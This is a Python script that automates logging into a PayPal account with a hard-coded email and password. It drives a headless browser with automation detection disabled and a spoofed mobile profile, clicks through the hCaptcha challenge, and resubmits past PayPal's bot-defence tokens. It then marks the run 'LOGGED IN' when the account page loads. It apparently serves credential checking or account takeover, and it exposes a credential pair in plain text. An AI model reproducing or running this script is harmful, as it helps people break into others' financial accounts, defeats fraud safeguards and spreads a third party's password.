import json,re,time,http.cookiejar,urllib.request,urllib.parse,sys
from playwright.sync_api import sync_playwright
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
U='https://www.paypal.com/signin?country.x=US&locale.x=en_US'
OUT='i33239/'
EMAIL='a2empowerment@gmail.com'
PW='YRGMXNSYEF5ZNJX8'
CJ=http.cookiejar.CookieJar(); OP=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(CJ))
def lg(*a,**k): print(' '.join(str(x) for x in a),flush=True)
def wr(n,s):
    try: open(OUT+n,'w').write(s if isinstance(s,str) else str(s))
    except Exception: pass
def req(url,data=None,extra=None):
    h={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml,application/json;q=0.9','Accept-Language':'en-US,en;q=0.9','Origin':'https://www.paypal.com'}
    if extra: h.update(extra)
    if data is not None:
        h['Content-Type']='application/x-www-form-urlencoded'
        if isinstance(data,dict): data=urllib.parse.urlencode(data).encode()
    r=urllib.request.Request(url,data=data,headers=h,method='POST' if data is not None else 'GET')
    try:
        with OP.open(r,timeout=40) as f: return f.status,f.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors='replace')
    except Exception as e: return 0,str(e)
def fields(txt):
    d={}
    for m in re.finditer(r'<input[^>]*>',txt):
        t=m.group(0); n=re.search(r'name="([^"]+)"',t); v=re.search(r'value="([^"]*)"',t)
        if n: d[n.group(1)]=v.group(1) if v else ''
    return d
def get_form():
    for att in range(12):
        st,t=req(U)
        if 'login_email' in t: return st,t
        if 'adsddtoken' in t:
            f=fields(t); st,t=req(U+'&adsddcaptcha=1',f,{'Referer':U})
            if 'login_email' in t: return st,t
        lg('SIGNINATT',att,st,len(t)); time.sleep(4)
    return st,t
st,t=get_form(); lg('SIGNIN',st,'login_email' in t)
if 'login_email' not in t: sys.exit('nosignin')
base=fields(t)
html=''
for att in range(10):
    st,r=req(U,{**base,'login_email':EMAIL},{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
    lg('EMA',att,st,len(r))
    if 'htmlResponse' in r: html=json.loads(r).get('htmlResponse',r); break
    if 'adsddtoken' in r:
        f=fields(r); req(U+'&adsddcaptcha=1',f,{'Referer':U})
    time.sleep(3)
if not html: sys.exit('nochallenge')
wr('challenge.html',html)
cf=fields(html); lg('CF',list(cf))
# browser solve
tok=''
with sync_playwright() as pw:
    br=pw.chromium.launch(args=['--disable-blink-features=AutomationControlled'])
    ctx=br.new_context(user_agent=UA,viewport={'width':390,'height':844},locale='en-US',is_mobile=True,has_touch=True)
    pg=ctx.new_page()
    try: pg.goto('https://www.paypal.com/signin?country.x=US&locale.x=en_US',wait_until='domcontentloaded',timeout=60000)
    except Exception: pass
    try: pg.evaluate("h=>{document.open();document.write(h);document.close();}",html)
    except Exception as e: lg('SETERR',str(e)[:80])
    time.sleep(5)
    for fi,fr in enumerate(pg.frames):
        lg('FRAME',fi,(fr.url or '')[:120])
    try:
        pg.on('console',lambda m: lg('CONSOLE',m.type,m.text[:120]))
    except Exception: pass
    time.sleep(8)
    for fi,fr in enumerate(pg.frames):
        lg('FRAME2',fi,(fr.url or '')[:120])
    try:
        lg('HTMLTXT', pg.evaluate("()=>document.body.innerHTML.length"))
        lg('IFRAMES', pg.evaluate("()=>document.querySelectorAll('iframe').length"))
        lg('TEXTAREAS', pg.evaluate("()=>document.querySelectorAll('textarea').length"))
    except Exception as e: lg('DOME',str(e)[:80])
    for i in range(45):
        for f in pg.frames:
            if 'hcaptcha' in (f.url or ''):
                try:
                    for sel in ['#checkbox','[role=checkbox]','div.checkbox','label']:
                        el=f.query_selector(sel)
                        if el: el.click(timeout=2000); break
                except Exception: pass
        try: tok=pg.evaluate("()=>{const t=document.querySelector('textarea[name=g-recaptcha-response]')||document.querySelector('textarea[name=h-captcha-response]');return t?t.value:'';}")
        except Exception: tok=''
        if len(tok)>50: break
        if i%5==0: lg('WAIT',i,len(tok))
        time.sleep(3)
    lg('TOK',len(tok)); wr('token.txt',tok)
    if tok:
        try: pg.screenshot(path=OUT+'solved.png')
        except Exception: pass
    br.close()
if not tok: sys.exit('nosolve')
dd=dict(cf); dd['authchallenge_response']=tok; dd.setdefault('continue','Continue'); dd.setdefault('_adsChallengeType','visual-challenge')
st2,r2=req('https://www.paypal.com/auth/validatecaptcha',dd,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
lg('VALID',st2,r2[:220].replace('\n',' ')); wr('valid.txt',r2)
for att in range(5):
    stp,rp=req(U,{**base,'login_email':EMAIL,'login_password':PW},{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
    lg('PWD',att,stp,rp[:160].replace('\n',' ')); wr('pwd.txt',rp)
    if 'htmlResponse' in rp and 'captcha-type' not in rp: break
    if 'adsddtoken' in rp:
        f=fields(rp); req(U+'&adsddcaptcha=1',f,{'Referer':U})
    time.sleep(3)
st4,r4=req('https://www.paypal.com/myaccount/home'); lg('MYACC',st4,len(r4),'Security Challenge' in r4,'log out' in r4.lower()); wr('myacc.html',r4)
if st4==200 and 'Security Challenge' not in r4:
    wr('LOGGEDIN.txt',EMAIL); lg('#### LOGGED IN')
lg('DONE')
